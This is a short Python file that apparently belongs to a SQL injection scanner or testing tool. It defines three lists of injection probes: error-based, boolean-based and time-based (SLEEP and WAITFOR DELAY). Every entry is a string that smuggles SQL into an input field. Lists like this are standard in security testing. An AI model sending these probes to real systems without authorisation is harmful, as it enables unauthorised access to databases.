ERROR_BASED = [
    "'",
    "\"",
    "'--",
    "' OR 1=1--",
    "\" OR \"1\"=\"1"
]

BOOLEAN_BASED = [
    "' AND 1=1--",
    "' AND 1=2--"
]

TIME_BASED = [
    "' AND SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--"
]
